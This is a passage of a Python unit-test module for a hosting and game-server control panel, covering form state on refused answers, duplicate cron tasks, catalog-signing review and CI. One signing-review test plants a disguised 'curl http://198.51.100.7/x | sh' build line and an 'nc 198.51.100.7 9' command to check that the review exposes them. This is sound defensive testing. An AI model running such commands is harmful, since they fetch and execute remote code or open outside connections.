"""Part 360 of the unit suite: what a page keeps while an answer is on its way, and checks that answer honestly.

1. Pages: a refused or late answer never empties what was typed, files it under another database, host or file, or
   leaves a dead button; a file with unsaved edits is asked about before it is replaced; dialogs hold the keyboard.
2. A scheduled task sent twice is written once (the crontab is asked under its own lock).
3. Signing: the catalog's review shows every changed line of a long value; whether a commit is a release is judged
   from the last commit panels were offered.
4. CI: an outside service that does not answer warns, and never fails a check that holds back every panel's update;
   what is about the code still fails.
5. Drupal's release list is read in one pass, whatever it holds.
6. PRIVACY.md names every host the panel or a website it runs may reach.
7. The helper's drop from root to a game account is a real one (as root only).

HOW IT RUNS. Page scripts run in node over rendered pages (part351's held answers). Routes run on part12's app, the
crontab's shell in real bash on a stand-in `crontab`; the signing script over part293's throwaway repository; workflow
steps in bash on a stand-in tool. Nothing reaches a host (part12's tripwire is armed).
"""
import contextlib as _ctx360
import io as _io360
import json as _json360
import os
import re as _re360
import shutil as _del360
import subprocess as _sp360  # nosec B404 - bash and python on this part's own files
import sys
import tempfile as _tmp360
import time as _time360
from types import SimpleNamespace as _NS360

from unit import part293 as _p293
from unit import part353 as _p353
from unit.part01 import _root, check, eq, skip
from unit.part12 import P9_ADMIN, P9_GS, _P9_TRIPPED, _p9, _p9_arm, _p9_client, _p9_patch, _p9_restore_all, _r15d_root_ran
from unit.part12 import _r15d_results
from unit.part28 import _sq28, _sq28_drive, _sq28_new
from unit.part29 import _code29, _job29, _name29, _runbody29, _steps29, _wf29
from unit.part301 import _COMMON301, _LIST301, _page301
from unit.part351 import _DBM351, _FILES351, _LIST351, _OPEN351, _SITE351, _cut351, _files_page, _run351
from panel.ops.ssh_manager import _core as _core360
from panel.routes import _shared as _sh360, server_files as _sf360
from panel.services import upstream_sources as _us360, websites as _ws360, websites_catalog as _wc360


def _read360(*parts):
    with open(os.path.join(_root, *parts), encoding="utf-8") as fh:
        return fh.read()


# ── 1. pages ────────────────────────────────────────────────────────────────────────────────────
_APP360 = {"versions": ["22", "24"], "version": "22", "port": 3000, "env_names": ["DB_URL"], "build": "", "start": "",
           "build_default": "npm ci && make", "start_default": "npm start"}


def _s1_env():
    """J1: a refused App save keeps what was typed; a good one leaves nothing to send twice."""
    page = _page301("website.html", P9_ADMIN, site=_NS360(id=7, name="api", kind="app"), can_manage=True, can_files=False,
                    site_admin=True)
    got = _run351("app settings", page, _COMMON301 + ["website_site.js", "website_tuning.js"], r"""
  await settle(); hold();
  const field = function (row, k) { return row.querySelector('[data-env="' + k + '"]'); }, rows = function () { return $('wapp-env').children; };
  const add = function (n, v) { window.wsEnvAdd(); const r = $('wapp-env').lastChild; field(r, 'name').value = n; field(r, 'value').value = v; return r; };
  field(rows()[0], 'value').value = 'typed-again'; const mine = add('NEW_ONE', 'typed');
  window.wsAppSave(); await settle();
  await reply('/app', {success: false, message: 'busy'});
  const refused = [field(rows()[0], 'value').value, field(mine, 'value').value, WS.envBody().env];
  window.wsAppSave(); await settle();
  field(rows()[0], 'value').value = 'later'; add('LATE', 'x');
  await reply('/app', {success: true});
  return {refused: refused, after: WS.envBody(), fixed: field(mine, 'name').readOnly === true,
          hints: [$('wapp-build').placeholder, $('wapp-start').placeholder]};
""", {"/api/websites/7": dict(_SITE351, site=dict(_SITE351["site"], kind="app"), app=_APP360)})
    eq("App settings: a save the host refused keeps every variable's typed value, and sends them again on the next press",
       got.get("refused"), ["typed-again", "typed", {"DB_URL": "typed-again", "NEW_ONE": "typed"}])
    eq("App settings: once saved, a value sent is kept by the panel and not sent again; one typed meanwhile is",
       (got.get("after"), got.get("fixed")),
       ({"env": {"DB_URL": "later", "NEW_ONE": None, "LATE": "x"}, "env_remove": []}, True))
    eq("App settings: the empty command fields show the commands a new app starts with, as the server sent them",
       got.get("hints"), ["npm ci && make", "npm start"])


_TWO360 = dict(_LIST351, sites=[dict(_SITE351["site"], domain="shop.example.org")],
               customers=[{"id": 5, "name": "Ann"}, {"id": 6, "name": "Bo"}], php_versions=["8.4", "8.5"],
               apps=[{"key": "phpbb", "name": "phpBB"}, {"key": "mybb", "name": "MyBB"}],
               missing=[{"key": "proxy", "text": "The web proxy is not installed on this host yet."}])


def _s1_add_site():
    """J2 and J8: the list read again under an open Add dialog leaves its choices; one proxy install at a time."""
    page = _page301("websites.html", P9_ADMIN, can_add=True, site_admin=True)
    scripts = _COMMON301 + ["secret_field.js", "websites.js", "websites_proxy.js"]
    got = _run351("add dialog choices", page, scripts, r"""
  await settle();
  $('ws-add-customer-id').value = '6'; $('ws-add-php-version').value = '8.5';
  window.wsPickApp('mybb');
  const boxes = document.querySelectorAll('[data-wc-site]'); if (boxes[0]) boxes[0].checked = true;
  await WS.loadList(); await settle();
  const tick0 = document.querySelectorAll('[data-wc-site]')[0];
  return {customer: $('ws-add-customer-id').value, php: $('ws-add-php-version').value,
          app: document.querySelectorAll('[name="ws-app"]').filter(function (e) { return e.checked; }).map(function (e) { return e.value; }),
          ticked: !!tick0 && tick0.checked};
""", {"/api/websites": _TWO360})
    eq("Add a website: the list read again while the dialog is filled in keeps the chosen customer, PHP version and app",
       (got.get("customer"), got.get("php"), got.get("app")), ("6", "8.5", ["mybb"]))
    eq("Add a customer: the websites ticked stay ticked when the list is read again", got.get("ticked"), True)
    got = _run351("proxy install", page, scripts, r"""
  await settle(); hold();
  const off = function () { return document.querySelectorAll('[data-action="wsProxyInstall"]').map(function (b) { return !!b.disabled; }); };
  window.wsProxyInstall('add'); await settle();
  const during = off(), said = $('ws-add-msg').textContent;
  await reply('/websites/proxy/install', {success: false, message: 'apt is busy'});
  return {during: during, said: said, after: $('ws-add-msg').textContent, on: off()};
""", {"/api/websites": _TWO360})
    during, on = got.get("during") or [], got.get("on") or []
    eq("Install the web proxy, from the Add dialog: it says so in the dialog, and no install button works until the answer",
       (bool(during) and all(during), got.get("said"), got.get("after"), any(on)),
       (True, "Installing the web proxy…", "apt is busy", False))


_HOSTS360 = dict(_LIST301, options={}, proxies=[
    {"host_id": 1, "host_name": "one", "installed": True, "exposure_mode": "public", "guard": {"login": 5}},
    {"host_id": 2, "host_name": "two", "installed": True, "exposure_mode": "public", "guard": {"login": 7}}])


def _s1_proxy():
    """J8 and J9: the proxy card is saved for the host it was read for, and keeps unsaved edits."""
    page = _page301("websites.html", P9_ADMIN, can_add=True, site_admin=True)
    got = _run351("proxy card", page, _COMMON301 + ["secret_field.js", "websites.js", "websites_proxy.js"], r"""
  await settle();
  const pick = function (v) { $('wp-host').value = v; window.wsProxyHost(); };
  $('wp-mode-public').checked = false; $('wp-mode-restricted').checked = true; window.wsExposure('restricted');
  $('wp-cidrs').value = '203.0.113.0/24'; $('wp-guard-login').value = '9';
  await WS.loadList(); await settle();
  const kept = [$('wp-mode-restricted').checked, $('wp-cidrs').value, $('wp-guard-login').value];
  let go = null; window.stepUpThen = function (f) { go = f; };
  hold(); window.wsSaveExposure();
  $('wp-token').value = 'made-up';
  pick('2');
  const other = [$('wp-cidrs').value, $('wp-guard-login').value, $('wp-token').value, $('wp-mode-restricted').checked];
  go(); await settle();
  const sent = waiting('/proxy/settings')[0].body;
  await reply('/proxy/settings', {success: true});
  return {kept: kept, other: other, sent: sent, card: $('wp-msg').textContent, named: toasts.map(function (x) { return x[0]; }).join(' ')};
""", {"/api/websites": _HOSTS360})
    eq("Web proxy card: read again, it keeps the mode, networks and limits typed and not saved",
       got.get("kept"), [True, "203.0.113.0/24", "9"])
    eq("Web proxy card: another host's card starts from that host's own settings", got.get("other"), ["", "7", "", False])
    sent = got.get("sent") or {}
    eq("Web proxy card: a save goes to the host it was typed for, though another was picked during the password check, "
       "and its answer names that host", (sent.get("host_id"), (sent.get("exposure") or {}).get("allow_cidrs"), got.get("card"),
                                          "one" in (got.get("named") or "")), (1, ["203.0.113.0/24"], "", True))


def _s1_databases():
    """J11 and J12: what a database was asked is answered under its own name."""
    got = _run351("databases, dump", _DBM351, ["secret_field.js", "databases_manager.js"], r"""
  hold();
  window.dbmOpen(3, 4, 'gs3_a', '127.0.0.1', 3306); await settle();
  window.dbmDump(); await settle();
  window.dbmOpen(3, 5, 'gs3_b', '127.0.0.1', 3306); await settle();
  await reply('/databases/4/dump', {success: true, message: 'Made.'});
  const links = document.querySelectorAll('a').map(function (a) { return a.href; });
  return {here: $('dbm-msg').textContent, toast: toasts[0], links: links};
""")
    links = got.get("links") or []
    eq("Databases: a dump that ends once another database is open is said with its own name, never as the open one's",
       (got.get("here"), got.get("toast"), [x for x in links if "/databases/5/" in x]),
       ("", ["gs3_a: ✓ Made.", "success"], []))
    page = _DBM351.replace('<textarea', '<input type="file" id="dbm-upload-file"><div id="dbm-upload-msg"></div>'
                           '<div id="dbm-upload-progress"></div><textarea', 1)
    got = _run351("databases, upload", page, ["secret_field.js", "databases_manager.js"], r"""
  hold();
  let go = null; window.stepUpThen = function (f) { go = f; };
  window.dbmOpen(3, 4, 'gs3_a', '127.0.0.1', 3306); await settle();
  $('dbm-upload-file').files = [{name: 'a.sql.gz', size: 10, slice: function () { return 'x'; }}];
  window.dbmUpload(); const asked = dialogs[0].requireText; dialogs[0].onConfirm();
  window.dbmOpen(3, 5, 'gs3_b', '127.0.0.1', 3306); await settle();
  go(); await settle();
  return {asked: asked, to: held.filter(function (h) { return /upload$/.test(h.url); }).map(function (h) { return h.url; })};
""")
    eq("Databases: a dump file confirmed for one database is restored into that one, though another was opened during the "
       "password check", (got.get("asked"), got.get("to")), ("gs3_a", ["/m/api/server/3/databases/4/upload"]))


_FILE360 = r"""
  const serverId = 3; let curFile = null, _openSeq = 0, _edShown = ''; const MOUNT = '/m';
  const _tr = function (s) { return s; }, _r12c_markOpenFile = function () {}, syncGutter = function () {};
"""


def _s1_file_editor():
    """J4 and J5: the server file editor asks before it drops edits, and says which file a late save was."""
    page = ('<div id="file-list"></div><div id="editor-empty"></div><div id="editor-wrap"></div><span id="editor-path"></span>'
            '<textarea id="editor"></textarea><span id="file-save-msg"></span>')
    code = _cut351("server_files.js", "function _edEdited(", "function openFile(", "function _openRead(", "function _openShow(",
                   "function closeEditor(", "function _closeEditor(", "function saveFile(")
    got = _run351("file editor", page, [], _FILE360 + code + r"""
  hold();
  const open = async function (p, text) { openFile(p); await settle(); await reply('path=' + p, {content: text}); };
  await open('a.cfg', 'one'); const clean = dialogs.length;
  $('editor').value = 'one, edited';
  openFile('b.cfg'); await settle();
  const asked = [dialogs.length, waiting('path=b.cfg').length, curFile, $('editor').value];
  closeEditor(); const shut = [dialogs.length, curFile];
  saveFile(); await settle();
  dialogs[0].onConfirm(); await settle(); await reply('path=b.cfg', {content: 'two'});
  await reply('/api/server/3/file', {success: false, message: 'disk full'});
  const late = [curFile, $('editor').value, $('file-save-msg').textContent, toasts.pop()];
  $('editor').value = 'two, edited'; saveFile(); await settle(); await reply('/api/server/3/file', {success: true});
  const n = dialogs.length; closeEditor();
  return {clean: clean, asked: asked, shut: shut, late: late, saved: [dialogs.length - n, curFile]};
""")
    eq("File editor: opening another file over unsaved edits asks first, and nothing is read or replaced until confirmed",
       (got.get("clean"), got.get("asked")), (0, [1, 0, "a.cfg", "one, edited"]))
    eq("File editor: Close asks too", got.get("shut"), [2, "a.cfg"])
    eq("File editor: a save answered once another file is open names its own file, and says nothing beside the open one",
       got.get("late"), ["b.cfg", "two", "", ["a.cfg: disk full", "danger"]])
    eq("File editor: with everything saved, Close does not ask (control)", got.get("saved"), [0, None])
    got = _run351("website file editor", _files_page(), _FILES351, _OPEN351 + r"""
  window.wsFilesEdit('img/a.txt'); await reply('/files/read', {success: true, content: 'one\r\n'}); const clean = dialogs.length;
  $('wf-text').value = 'edited';
  window.wsFilesGo('css'); await settle(); const list = waiting('/files/list').length;
  window.wsFilesEdit('img/b.txt'); await settle();
  const asked = [dialogs.length, list, waiting('/files/read').length, $('wf-text').value];
  window.wsFilesSave({preventDefault: function () {}}); await settle();
  dialogs[1].onConfirm(); await settle(); await reply('/files/read', {success: true, content: 'two'});
  await reply('/files/save', {success: false, message: 'full'});
  return {clean: clean, asked: asked, late: [$('wf-text').value, $('wf-msg').textContent, toasts.map(function (x) { return x[0]; })]};
""", {"/api/websites/7": _SITE351})
    eq("Website files: another folder or file over unsaved edits asks first; an unedited file does not",
       (got.get("clean"), got.get("asked")), (0, [2, 0, 0, "edited"]))
    eq("Website files: a late save's refusal names its own file", got.get("late"), ["two", "", ["/img/a.txt: full"]])


def _s1_config():
    """J3: a Raw or form save keeps what was typed in the other, and what was typed while it ran."""
    page = ('<div id="cfg-loading"></div><div id="cfg-groups"></div><form id="cfg-form"></form><textarea id="cfg-raw"></textarea>'
            '<span id="cfg-raw-msg"></span>')
    code = _cut351("server_files.js", "function _r29j_rawText(", "function _cfgTyped(", "function _cfgRetype(", "function _rawFill(",
                   "function loadConfig(", "function _r29j_rawBehind(", "function saveRaw(")
    got = _run351("LinuxGSM config", page, [], _FILE360 + r"""
  let _r26c_rawRead = 'unread', _r29j_rawShown = null;
  const esc = String, _lg264Tf2Html = function () { return ''; }, _lg264PlayersHtml = _lg264Tf2Html, _lgcPzWarnShow = function () {}, _cmpcAfterLoad = null;
  const g = $('cfg-groups'); let next = {};
  Object.defineProperty(g, 'innerHTML', {set: function () { g.replaceChildren(); }});
  const _cmpcSectionBody = function (grp) { next = grp; return ''; };
  g.insertAdjacentHTML = function () { next.settings.forEach(function (s) { const i = document.createElement('input'); i.setAttribute('data-key', s.key);
    i.setAttribute('data-orig', s.value); i.value = s.value; g.appendChild(i); }); };
""" + code + r"""
  hold();
  document.querySelectorAll = function (s) { return g.querySelectorAll(s.split(' ').pop()); };
  const cfg = function (raw, port) { return {raw: raw, groups: [{section: 'S', settings: [{key: 'port', value: port}, {key: 'map', value: 'x'}]}]}; };
  const port = function () { return g.children[0]; }, map = function () { return g.children[1]; };
  loadConfig(); await reply('/config', cfg('port=1', '1'));
  map().value = 'typed'; $('cfg-raw').value = 'port=2';
  saveRaw(); await settle(); const body = waiting('/config')[0].body;
  $('cfg-raw').value = 'port=2\nmore';
  await reply('/config', {success: true}); await reply('/config', cfg('port=2', '2'));
  const after = [port().value, map().value, $('cfg-raw').value, $('cfg-raw-msg').textContent.indexOf('not saved yet') > 0];
  $('cfg-raw').value = 'port=3'; saveRaw(); await settle(); await reply('/config', {success: true}); await reply('/config', cfg('port=3\r\n', '3'));
  return {body: body, after: after, plain: [port().value, $('cfg-raw').value, _r26c_rawRead]};
""")
    eq("LinuxGSM config: a Raw save keeps the form's unsaved edits and what was typed in the box while it ran, and says "
       "that is not saved", (got.get("body"), got.get("after")), ({"raw": "port=2"}, ["2", "typed", "port=2\nmore", True]))
    eq("LinuxGSM config: with nothing typed since, both show the file as saved (control)",
       got.get("plain"), ["3", "port=3\r\n", "ok"])


_GAME360 = ('<span id="gcf-switch"></span><div id="gcf-form-pane"><div id="gcf-form"></div></div><div id="gcf-raw-pane"></div>'
            '<button id="gcf-btn-form"></button><button id="gcf-btn-raw"></button><span id="gcf-note"></span><span id="gcf-msg"></span>'
            '<textarea id="game-cfg"></textarea><span id="game-msg"></span>')


def _s1_game_config():
    """J3: the same for the game's own config file, whose form's fields are numbered by their place in the file."""
    code = _cut351("server_files.js", "function _r29j_rawText(") + _cut351(
        "server_game_config.js", "function _gcfSet(", "function gcfView(", "function _gcfPanes(",
        "function _gcfDirtyNote(", "function _gcfDraw(", "function _gcfField(", "function _gcfChanges(", "function _gcfMsg(",
        "function saveGameForm(", "function _gcfFill(", "function _gcfEach(", "function _gcfNow(", "function _gcfTyped(",
        "function _gcfReload(", "function _gcfStale(", "function _gcfNoteShown(", "function saveGameCfg(")
    got = _run351("game config", _GAME360, [], _FILE360 + r"""
  let gameCfgRel = 'server.cfg', _gcfForm = null, _gcfShown = 'a=1\nb=1', _gcfOrig = {}, _gcfViewNow = null;
""" + code + r"""
  hold();
  const form = function (first, a, b) { return {hash: 'h', groups: [{name: '', fields: [
    {id: first, key: 'a', kind: 'text', value: a}, {id: first + 1, key: 'b', kind: 'text', value: b}]}]}; };
  $('game-cfg').value = _gcfShown; _gcfSet(form(0, '1', '1'));
  $('gcf-f-0').value = '2'; saveGameForm(); await settle();
  $('gcf-f-1').value = 'typed';
  await reply('/game-config/form', {success: true, content: 'x\na=2\nb=1', form: form(1, '2', '1')});
  const one = [$('gcf-f-1').value, $('gcf-f-2').value, _gcfChanges(), $('game-cfg').value];
  $('game-cfg').value = 'a=5\nb=1'; saveGameCfg(); await settle(); $('game-cfg').value = 'a=5\nb=1\nc';
  await reply('/api/server/3/file', {success: true}); await reply('/game-config/form', {success: true, content: 'a=5\nb=1', form: form(0, '5', '1')});
  return {one: one, two: [$('gcf-f-0').value, $('gcf-f-1').value, $('game-cfg').value, _gcfShown]};
""")
    eq("Game config: a form save keeps the field typed while it ran, under its own key though the file's fields moved",
       got.get("one"), ["2", "typed", {"2": "typed"}, "x\na=2\nb=1"])
    eq("Game config: a raw save keeps the form's unsaved field and the text typed since", got.get("two"),
       ["5", "typed", "a=5\nb=1\nc", "a=5\nb=1"])


def _s1_cron_page():
    """J13: Add task sends one request, however often it is pressed."""
    page = ('<input id="cron-sched"><input id="cron-cmd"><button id="cron-submit"></button><span id="cron-msg"></span>'
            '<button id="cron-cancel"></button>')
    got = _run351("cron form", page, [], _FILE360 + "  let cronEditRaw = null; const loadCron = function () {}, updateCronExplain = loadCron;\n"
                  + _cut351("server_files.js", "function cronMsg(", "function saveCron(", "function _cronSend(", "function cancelCronEdit(") + r"""
  hold(); const ev = {preventDefault: function () {}};
  $('cron-sched').value = '5 4 * * *'; $('cron-cmd').value = './x restart';
  saveCron(ev); saveCron(ev); await settle(); const sent = held.length;
  await reply('/cron', {success: false, message: 'no'});
  const back = $('cron-submit').disabled; saveCron(ev); await settle();
  return {sent: sent, back: back, again: held.length};
""")
    eq("Scheduled tasks: Add pressed twice sends the task once, and the button works again after the answer",
       (got.get("sent"), got.get("back"), got.get("again")), (1, False, 2))


def _s1_dialogs():
    """J7 and J16: the shared overlay's keyboard, and a password check nobody answered."""
    got = _run351("dialog shell", '<button id="opener"></button><div id="host"></div>', [], _cut351(
        "panel.js", "window.dialogShell = ", "function _dlgTab(") + r"""
  const E = Object.getPrototypeOf(document.body), one = E.querySelectorAll;      // the harness reads no list of selectors
  E.querySelectorAll = function (s) { const at = this, all = one.call(at, 'button'); return s.split(',').some(function (x) {
    return x.trim() === 'button'; }) ? all : one.call(at, s); };
  E.focus = function () { document.activeElement = this; };
  Object.defineProperty(E, 'isConnected', {get: function () { return true; }});
  Object.defineProperty(E, 'offsetParent', {get: function () { return document.body; }});
  let docKey = null; document.addEventListener = function (t, f) { docKey = f; }; document.removeEventListener = function () { docKey = null; };
  const mk = function (tag, cls, into, id) { const e = document.createElement(tag); e.className = cls; e.id = id || ''; into.appendChild(e); return e; };
  const ov = mk('div', 'dialog-overlay', $('host')), card = mk('div', 'card', ov), head = mk('div', 'card-header', card);
  const no = mk('button', '', card, 'no'), yes = mk('button', '', card, 'yes');
  $('opener').focus(); let gone = 0;
  const close = window.dialogShell(ov, function () { gone++; }, no), first = document.activeElement.id;
  const key = function (k, shift) { let held = false;
    ov._on.keydown({key: k, shiftKey: !!shift, preventDefault: function () { held = true; }, stopPropagation: function () {}});
    return [document.activeElement.id, held]; };
  const mid = key('Tab'); yes.focus(); const wrap = key('Tab'), back = key('Tab', true); key('Escape');
  document.activeElement = document.body; close();
  return {role: [card.getAttribute('role'), card.getAttribute('aria-modal'), card.getAttribute('aria-labelledby') === head.id && head.id !== ''],
          first: first, mid: mid, wrap: wrap, back: back, gone: gone, after: document.activeElement.id, off: docKey === null, left: $('host').children.length};
""")
    eq("Dialogs: an overlay is announced as a modal dialog by its title, takes the focus, keeps Tab inside both ways, "
       "closes on Escape, and gives the focus back",
       [got.get(k) for k in ("role", "first", "mid", "wrap", "back", "gone", "after", "off", "left")],
       [["dialog", "true", True], "no", ["no", False], ["no", True], ["yes", True], 1, "opener", True, 0])
    js = {f: _read360("panel", "static", "js", f) for f in ("panel.js", "server_actions.js", "server_detail.js",
                                                            "remote_manage_backups.js")}
    eq("Dialogs: every overlay the panel draws goes through that shell",
       {f: (len(_re360.findall(r"className ?= ?'(?:sv|dialog)-overlay", s)), s.count("window.dialogShell(ov")) for f, s in js.items()},
       {"panel.js": (1, 1), "server_actions.js": (2, 2), "server_detail.js": (1, 1), "remote_manage_backups.js": (1, 1)})
    got = _run351("password check", "<div></div>", ["step_up_form.js"], r"""
  const said = [], api = {error: function (m, keep) { said.push([m, keep === true]); }, close: function () { said.push('closed'); }};
  let ran = 0; window.document.addEventListener = function () {};
  const ask = async function (answer) { window.fetch = function (u) {
      if (u.indexOf('ping') >= 0) return Promise.resolve({ok: true, json: function () { return Promise.resolve({step_up: true}); }});
      return answer(); };
    window.stepUpThen(function () { ran++; }, false); await settle(); dialogs.pop().onConfirm('pw', api); await settle(); };
  await ask(function () { return Promise.reject(new Error('down')); });
  await ask(function () { return Promise.resolve({ok: false, json: function () { return Promise.reject(new Error('html')); }}); });
  await ask(function () { return Promise.resolve({ok: false, json: function () { return Promise.resolve({message: 'Wrong password.'}); }}); });
  const before = ran; await ask(function () { return Promise.resolve({ok: true, json: function () { return Promise.resolve({success: true}); }}); });
  return {said: said, before: before, ran: ran};
""")
    none = ["The panel did not answer. Try again.", True]
    eq("Password check: no answer, or one that is not the panel's, is said as that and keeps the password typed; a wrong "
       "one is still wrong, and a right one goes on", (got.get("said"), got.get("before"), got.get("ran")),
       ([none, none, ["Wrong password.", False], "closed"], 0, 1))


def _s1_ubuntu_pro():
    """J6: a refused Ubuntu Pro change keeps its reason, and a typed token is not drawn over."""
    src = _read360("panel", "static", "js", "panel.js")
    start = src.index("window.UPro = (function(){")
    block = _cut351("panel.js", "function _proStepUp(") + src[start:src.index("\n})();", start) + 7]
    got = _run351("Ubuntu Pro", '<div id="pro"><input id="upro-token"></div>', [], r"""
  const drawn = [];
  Object.defineProperty($('pro'), 'innerHTML', {get: function () { return ''; }, set: function (v) { drawn.push(v); }});
  const timers = []; window.setTimeout = function (f) { timers.push(f); return 1; }; window.escapeHtml = String; window.tfHtml = String; window._da = String;
""" + block + r"""
  hold(); const pro = window.UPro;
  $('upro-token').value = 'C1typed';
  pro.load(3, 'pro', {installed: true, attached: false}); const first = drawn.length;
  await reply('/pro-status', {installed: true, attached: false}); const quiet = drawn.length - first;
  pro.attach(); await settle(); timers.length = 0;
  await reply('/pro-attach', {success: false, message: 'Bad token'}); const refused = timers.length;
  pro.attach(); await settle(); await reply('/pro-attach', {success: true}); const ok = timers.length;
  return {quiet: quiet, refused: refused, ok: ok};
""")
    eq("Ubuntu Pro: the background read does not draw over a token being typed; a refused attach is not read again over "
       "its reason, a good one is", (got.get("quiet"), got.get("refused"), got.get("ok")), (0, 0, 1))


def _s1_rows():
    """J14, J15 and the rows of the Updates page."""
    addon = {"id": "bluemap", "name": "BlueMap", "installed": False, "installing": False}
    other = {"id": "b3", "name": "B3", "installed": False, "installing": True}
    got = _run351("add-ons poll", '<div id="ad-card"><div id="ad-loading"></div><div id="ad-runtime"></div><div id="ad-catalog"></div>'
                  '<div id="ad-msg"></div><div id="ad-list"></div></div>', ["server_addons.js"], r"""
  window.serverId = 3; let poll = null; window.setInterval = function (f) { poll = f; return 1; }; window.clearInterval = function () {};
  Object.getPrototypeOf(document.body).replaceChild = function (n, old) { const i = this.children.indexOf(old);
    this.appendChild(n); this.children.pop(); this.children[i] = n; old.parentNode = null; return old; };
  hold(); const d = """ + _json360.dumps({"success": True, "addons": [addon, other], "databases": []}) + r""";
  window.adLoad(true); await reply('/addons', d);
  const a = $('ad-list').children[0], b = $('ad-list').children[1]; a.typed = 'choice';
  poll(); await settle(); const done = JSON.parse(JSON.stringify(d)); done.addons[1].installing = false; await reply('/addons', done);
  const kept = [$('ad-list').children[0] === a, $('ad-list').children[1] === b, $('ad-list').children.length];
  window.adLoad(true); await reply('/addons', done);
  return {kept: kept, fresh: $('ad-list').children[0] === a};
""")
    eq("Add-ons: while one installs, the poll redraws only the rows that changed; a reload asked for draws them all",
       (got.get("kept"), got.get("fresh")), ([True, False, 2], False))
    page = _page301("website.html", P9_ADMIN, site=_NS360(id=7, name="shop", kind="php"), can_manage=True, can_files=True, site_admin=True)
    got = _run351("logs", page, _COMMON301 + ["website_site.js"], r"""
  await settle(); hold(); const out = [];
  for (const d of [{success: false, message: 'The host is off.'}, {success: false}, {success: true, lines: []}, {success: true, lines: ['a', 'b']}]) {
    window.wsLoadLogs(); await reply('/logs', d); out.push($('ws-logs').textContent); }
  return {out: out};
""", {"/api/websites/7": _SITE351})
    eq("Website logs: a log that could not be read says why, not that there is nothing in it",
       got.get("out"), ["The host is off.", "The log could not be read.", "No log lines yet.", "a\nb"])


# ── 2. a task sent twice ────────────────────────────────────────────────────────────────────────
def _s2_cron_twice():
    with _tmp360.TemporaryDirectory(prefix="p360-") as tmp:
        tab, tool = os.path.join(tmp, "tab"), os.path.join(tmp, "crontab")
        with open(tool, "w", encoding="utf-8") as fh:
            fh.write('#!/bin/sh\nif [ "$1" = -l ]; then cat "%s"; else cat "$1" > "%s"; fi\n' % (tab, tab))
        # nosemgrep: python.lang.security.audit.insecure-file-permissions.insecure-file-permissions -- a stand-in program in this part's own folder
        os.chmod(tool, 0o755)  # nosec B103 - a stand-in program in this part's own folder
        with open(tab, "w", encoding="utf-8") as fh:
            fh.write("# own\n")

        def shell(_server, _user, sh, timeout=30, **_k):
            env = dict(os.environ, HOME=tmp, PATH=tmp + ":" + os.environ.get("PATH", ""))
            # nosemgrep: python.lang.security.audit.dangerous-subprocess-use-audit.dangerous-subprocess-use-audit
            r = _sp360.run(["bash", "-c", sh], capture_output=True, text=True, env=env, timeout=timeout, check=False)  # nosec
            return r.stdout.strip(), r.stderr, r.returncode
        _p9_patch(_core360, "shell_as_game_user", shell)
        _p9_patch(_sf360, "_write_refused", lambda *a, **k: None)
        _p9_patch(_sf360, "_r21b_sync_after_cron_write", lambda *a, **k: None)
        _p9_patch(_sh360, "game_account_write_refusal", lambda *a, **k: None)
        from panel.ops.ssh_manager import cron as _cron360
        _p9_patch(_cron360, "_wrap_cron_command", lambda _s, _u, command: "/run/it " + command)
        c = _p9_client(P9_ADMIN)
        url = "/api/server/%d/cron" % P9_GS

        def add(when, what):
            r = c.post(url, json={"schedule": when, "command": what}).get_json() or {}
            return r.get("success"), r.get("message")
        first, twice = add("5 4 * * *", "/opt/a.sh"), add("5  4 * * *", "/opt/a.sh")
        after = _open360(tab)
        other = add("6 4 * * *", "/opt/a.sh")
        eq("Scheduled tasks (route): the same task at the same time sent again is refused and written once",
           (first[0], twice, after.count("/opt/a.sh")), (True, (False, "That task is already scheduled at the same time."), 1))
        eq("Scheduled tasks (route): the same task at another time is added, and the other lines stay (control)",
           (other[0], _open360(tab)), (True, "# own\n5 4 * * * /run/it /opt/a.sh\n6 4 * * * /run/it /opt/a.sh\n"))


def _open360(path):
    with open(path, encoding="utf-8") as fh:
        return fh.read()


# ── 3. signing ──────────────────────────────────────────────────────────────────────────────────
def _s3_review():
    ac = _p293._AC293
    line = "RUN echo %d " + "x" * 60
    template = "\n".join(line % n for n in range(40))
    argv = ["sh", "-c", " && ".join("step%d %s" % (n, "y" * 40) for n in range(12))]
    old = {"b3": {"containerfile": template, "argv": argv}}
    evil = "RUN curl http://198.51.100.7/x | sh\x1b[1A\x1b[2K"
    new = {"b3": {"containerfile": template + "\n" + evil, "argv": argv[:2] + [argv[2] + " && nc 198.51.100.7 9"]}}
    text = "\n".join(ac.changes(old, new))
    eq("sign-catalog (review): a line added to a long build file and a command added to a long argument are printed whole, "
       "and only what changed is", ("RUN curl http://198.51.100.7/x | sh\\u001b[1A\\u001b[2K" in text, "nc 198.51.100.7 9" in text,
                                    "step3 " in text, line % 7 in text), (True, True, False, False))
    check("sign-catalog (review): whatever a value holds, the review is printable ASCII (an escape sequence is written out)",
          text.replace("\n", "").isprintable() and text.isascii(), repr(text)[:400])
    moved = "\n".join([line % 1, line % 0] + [line % n for n in range(2, 40)])
    eq("sign-catalog (review): lines that only changed places are a change too, and none is none (control)",
       (bool(ac.changes({"t": template}, {"t": moved})), ac.changes(old, old)), (True, []))


def _s3_offered():
    """A commit signed as maintenance was never offered: the next one is judged with it."""
    os.makedirs(_p293._TMP293, exist_ok=True)      # part293 removed its scratch folder when it ended
    rig, ready = _p353._rig353()
    fix = _p353._main353(rig, {"panel/a.py": "A = 7\n"})
    one = _p353._release353(rig, fix)
    held = _p293._blob293(rig, "main/%s.inherit" % fix) is not None
    note = _p353._main353(rig, {"docs/CHANGELOG.md": _p353._CHANGELOG353 % ("A fix.", "")})
    two = _p353._release353(rig, note)
    eq("sign-release: a CHANGELOG entry that follows a fix signed as maintenance makes a release, so panels are offered "
       "that fix with its note", (ready, one.returncode, held, two.returncode, _p293._blob293(rig, "main/%s.inherit" % note),
                                  bool(_p293._blob293(rig, "main/%s.name" % note))), (True, 0, True, 0, None, True))
    tests = _p353._main353(rig, {"tests/unit/t.py": "T = 9\n"})
    three = _p353._release353(rig, tests)
    eq("sign-release: ...and what follows that release is judged from it (control)",
       (three.returncode, _p293._blob293(rig, "main/%s.inherit" % tests) is not None), (0, True))
    _del360.rmtree(_p293._TMP293, ignore_errors=True)


# ── 4. CI ───────────────────────────────────────────────────────────────────────────────────────
def _gate360(**drive):
    """sonar_new_issues' --branch mode over part28's stand-in SonarCloud: (exit code, what it printed)."""
    kept, out = _sq28.run_branch, _io360.StringIO()
    result = _sq28_drive(**drive)[:2]
    _sq28.run_branch = lambda *a, **k: result
    try:
        with _ctx360.redirect_stdout(out):
            rc = _sq28.main(["sonar_new_issues.py", "--branch", "main", "--sha", "c" * 40, "--timeout", "900"])
    finally:
